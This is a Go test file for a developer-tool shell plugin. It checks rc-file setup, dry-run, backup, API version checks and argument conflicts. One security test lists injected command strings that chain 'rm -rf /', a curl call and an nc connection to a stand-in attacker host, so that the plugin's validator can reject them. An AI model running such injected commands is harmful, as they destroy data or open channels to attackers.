package main_test

import (
	"context"
	"os"
	"path/filepath"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest/testhost"
	main "github.com/jameswlane/devex/packages/tool-shell"
)

var _ = Describe("Shell Tool", func() {
	var plugin *main.ShellPlugin

	BeforeEach(func() {
		plugin = main.NewShellPlugin()
	})

	Describe("Manifest", func() {
		It("advertises protocol v2 metadata and commands", func() {
			info := plugin.Info()
			Expect(info.APIVersion).To(Equal(sdk.APIVersion))
			Expect(info.Name).To(Equal("tool-shell"))
			Expect(info.Provides).To(ContainElement("shell"))
			Expect(info.Roles).To(ContainElement("shell"))
			Expect(info.SupportsDescribe).To(BeTrue())
		})
	})

	Describe("ExecuteRequest", func() {
		Context("with CLI setup request shapes", func() {
			It("configures only selected_shell from shell_configuration.go", func() {
				home := GinkgoT().TempDir()
				testhost.SetHome(GinkgoT(), home)
				GinkgoT().Setenv("SHELL", "/bin/zsh")

				req := sdktest.NewRequest("setup").
					Settings(map[string]any{"selected_shell": "bash"}).
					Build()
				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results).To(HaveLen(1))
				Expect(resp.Results[0].Item).To(Equal("bash"))
				Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))
				Expect(resp.Results[0].Changes).NotTo(BeEmpty())
				Expect(filepath.Join(home, ".bashrc")).To(BeAnExistingFile())
				Expect(filepath.Join(home, ".zshrc")).NotTo(BeAnExistingFile())
			})

			It("configures shell from the typed shell setting setup actions send", func() {
				home := GinkgoT().TempDir()
				testhost.SetHome(GinkgoT(), home)
				GinkgoT().Setenv("SHELL", "/bin/bash")

				req := sdktest.NewRequest("setup").
					Settings(map[string]any{"shell": "fish"}).
					Build()
				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results[0].Item).To(Equal("fish"))
				Expect(filepath.Join(home, ".config", "fish", "config.fish")).To(BeAnExistingFile())
			})

			It("rejects the removed config/parameters wrappers under strict settings", func() {
				req := sdktest.NewRequest("setup").
					Settings(map[string]any{"config": map[string]any{"shell": "fish"}}).
					Build()
				req.Options.StrictSettings = true
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(MatchError(ContainSubstring("unsupported flag --config")))
			})

			It("honors dry_run without modifying rc files", func() {
				home := GinkgoT().TempDir()
				testhost.SetHome(GinkgoT(), home)

				req := sdktest.NewRequest("setup").
					Settings(map[string]any{"selected_shell": "bash"}).
					DryRun(true).
					Build()
				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results).To(HaveLen(1))
				Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
				Expect(filepath.Join(home, ".bashrc")).NotTo(BeAnExistingFile())
			})
		})

		Context("with invalid commands", func() {
			It("should return error for unknown command", func() {
				req := sdktest.NewRequest("invalid-command").Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			})
		})

		Context("with mismatched API version", func() {
			It("refuses requests with a different api_version", func() {
				req := sdktest.NewRequest("setup").APIVersion(1).Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("API version"))
			})
		})

		Context("config and backup commands", func() {
			It("checks shell config status and backs up files honoring dry_run", func() {
				home := GinkgoT().TempDir()
				testhost.SetHome(GinkgoT(), home)
				GinkgoT().Setenv("SHELL", "/bin/bash")

				bashrc := filepath.Join(home, ".bashrc")
				Expect(os.WriteFile(bashrc, []byte("# existing\n"), 0o600)).To(Succeed())

				cfgResp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("config").Build())
				Expect(err).NotTo(HaveOccurred())
				Expect(cfgResp.Results[0].Status).To(Equal(sdk.StatusNotInstalled))

				dryResp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("backup").DryRun(true).Build())
				Expect(err).NotTo(HaveOccurred())
				Expect(dryResp.Results[0].Status).To(Equal(sdk.StatusPlanned))

				backupResp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("backup").Build())
				Expect(err).NotTo(HaveOccurred())
				Expect(backupResp.Results[0].Status).To(Equal(sdk.StatusInstalled))
				Expect(backupResp.Results[0].Changes).To(HaveLen(1))
			})
		})
	})

	Describe("Security", func() {
		Context("command validation", func() {
			It("should reject commands with dangerous characters", func() {
				dangerousCommands := []string{
					"setup; rm -rf /",
					"switch && curl malicious.com",
					"config | nc attacker.com 4444",
				}

				for _, cmd := range dangerousCommands {
					req := sdktest.NewRequest(cmd).Build()
					_, err := sdktest.RunProvider(context.Background(), plugin, req)
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("potentially dangerous character"))
				}
			})
		})
	})

	Describe("Command arguments", func() {
		var (
			home     string
			recorder *sdktest.Recorder
		)

		BeforeEach(func() {
			// NewRecorder sets its own home, so the checked one must come after it.
			recorder = sdktest.NewRecorder(GinkgoT(), "which", "chsh")
			home = GinkgoT().TempDir()
			testhost.SetHome(GinkgoT(), home)
			GinkgoT().Setenv("SHELL", "/bin/bash")
		})

		noCallsOrWrites := func(commands ...string) {
			for _, cmd := range append(commands, "chsh", "sudo") {
				Expect(recorder.Calls(cmd)).To(BeEmpty(), cmd)
			}
			entries, err := os.ReadDir(home)
			Expect(err).NotTo(HaveOccurred())
			Expect(entries).To(BeEmpty())
		}

		DescribeTable("refuses a second item or a name conflicting with shell settings",
			func(command string) {
				cases := []struct {
					settings map[string]any
					items    []main.ShellItem
					want     string
				}{
					{
						items: []main.ShellItem{{ID: "bash"}, {ID: "zsh"}},
						want:  command + " takes one shell, as an argument or with --shell",
					},
					{
						settings: map[string]any{"shell": "zsh"},
						items:    []main.ShellItem{{ID: "bash"}},
						want:     command + " got a shell as an argument and another from --shell or your config; give only one",
					},
					{
						settings: map[string]any{"selected_shell": "zsh"},
						items:    []main.ShellItem{{ID: "bash"}},
						want:     command + " got a shell as an argument and another from --selected-shell or your config; give only one",
					},
					{
						settings: map[string]any{"shell": "bash", "selected_shell": "zsh"},
						want:     command + " got conflicting shells from --shell, --selected-shell, or your config; give only one",
					},
					{
						items: []main.ShellItem{{}},
						want:  command + " takes one shell, as an argument or with --shell",
					},
				}
				for _, tc := range cases {
					for _, dryRun := range []bool{false, true} {
						b := sdktest.NewRequest(command).DryRun(dryRun)
						if len(tc.settings) > 0 {
							b = b.Settings(tc.settings)
						}
						for _, item := range tc.items {
							b = b.Item(item)
						}
						_, err := sdktest.RunProvider(context.Background(), plugin, b.Build())
						Expect(err).To(MatchError(ContainSubstring(tc.want)))
					}
				}
				noCallsOrWrites("which")
			},
			Entry("setup", "setup"),
			Entry("switch", "switch"),
			Entry("config", "config"),
			Entry("backup", "backup"),
		)

		DescribeTable("accepts a name matching the shell setting",
			func(command string) {
				recorder.Script("which", []string{"bash"}, sdktest.Response{Stdout: "/usr/bin/bash\n"})
				req := sdktest.NewRequest(command).
					DryRun(true).
					Settings(map[string]any{"shell": "bash"}).
					Item(main.ShellItem{ID: "bash", Packages: []string{"bash"}}).
					Build()
				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				res, ok := resp.ResultFor("bash")
				Expect(ok).To(BeTrue(), "%+v", resp.Results)
				Expect(res.Status).NotTo(Equal(sdk.StatusFailed))
				// The switch preview looks up the shell's path, and changes nothing.
				noCallsOrWrites()
			},
			Entry("setup", "setup"),
			Entry("switch", "switch"),
			Entry("config", "config"),
			Entry("backup", "backup"),
		)
	})
})
